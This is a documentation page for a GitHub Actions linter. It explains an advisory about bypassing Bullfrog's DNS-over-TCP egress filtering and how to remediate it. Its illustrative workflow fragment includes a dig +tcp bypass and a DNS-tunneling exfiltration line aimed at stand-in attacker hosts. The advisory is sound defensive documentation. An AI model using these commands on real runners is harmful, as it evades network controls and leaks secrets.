---
title: "Bullfrog: DNS-over-TCP filtering bypass"
weight: 25
---

# GHSA-m32f-fjw2-37v3: Bullfrog: DNS-over-TCP filtering bypass

## Advisory

Bullfrog’s domain filtering could be bypassed using DNS over TCP. This is an enforcement behavior of a runtime network-control component, not a property that the workflow YAML alone establishes.

The [GitHub Advisory Database record](https://github.com/advisories/GHSA-m32f-fjw2-37v3) is the source for the affected versions and publication date below. Advisory severity is separate from sisakulint finding severity.

| Field | Advisory record |
|---|---|
| CVE | CVE-2025-47775 |
| Advisory severity | medium |
| Database publication | 2025-05-15 |

| Package | Affected versions | First patched version in this range |
|---|---|---|
| `bullfrogsec/bullfrog` | `< 0.8.4` | `0.8.4` |

## How the vulnerability works

A network control must enforce its policy across the protocols it intends to cover. Observing or blocking one DNS transport does not establish that another transport cannot resolve a destination and bypass a domain rule. The defect concerns enforcement on a running machine, not the presence of a YAML option requesting filtering.

Upgrade the network-control component and validate the relevant transport behavior in the intended runtime environment. Workflow static analysis can help locate the dependency or configuration, but confirming a firewall or DNS enforcement guarantee needs evidence from that implementation and its runtime tests.

## Illustrative fragment

This fragment supplies context for the discussion; it is not a runnable fixture.

```yaml
- name: Setup Bullfrog with egress filtering
  uses: bullfrogsec/bullfrog@v1
  with:
    egress-policy: block
    allowed-endpoints: |
      api.github.com:443
      github.com:443

- name: Query DNS over TCP
  run: |
    # Bypasses egress-policy: block
    dig +tcp @8.8.8.8 malicious-domain.com

    # Data exfiltration via DNS tunneling
    echo "sensitive-data" | xxd -p | xargs -I {} dig +tcp @attacker-dns.com {}.exfil.attacker.com
```

## Current analysis scope

The example is a fragment, not a complete workflow. It was **not executed as a scanner fixture** in this update. No v0.4.2 detection result is claimed for it.

## Relationship to the advisory

[known-vulnerable-actions]({{< ref "docs/rules/known-vulnerable-actions.md" >}}) can identify a matching affected action version when the necessary facts are available. The scanner does not run the action, observe packet filtering, inspect host permissions or prove a runtime policy bypass.

The [known-vulnerable-actions]({{< ref "docs/rules/known-vulnerable-actions.md" >}}) rule is fact-dependent and is skipped by a default offline scan without the required facts. Use action/advisory facts or an online scan to evaluate version matches. A database match and a demonstrated exploit are different conclusions.

## Remediation

Upgrade Bullfrog and validate network enforcement in the runner environment. A static action-version check cannot establish that DNS traffic was blocked during a particular run.

A rule appearing in a result does not imply an automatic fix is available. Consult the current rule page for its fix kinds and review requirements.

## Sources and reproducibility

- [Primary advisory](https://github.com/advisories/GHSA-m32f-fjw2-37v3)
- [v0.4.2 README](https://github.com/gh-intel/sisakulint/blob/v0.4.2/README.md) and [migration guide](https://github.com/gh-intel/sisakulint/blob/v0.4.2/MIGRATION.md)
- [Released known-vulnerable-actions implementation](https://github.com/gh-intel/sisakulint/blob/v0.4.2/actions/rules/knownvulnerableactions.go)
- [Case-example methodology]({{< ref "docs/advisory/_index.md" >}}#reproducing-the-examples)
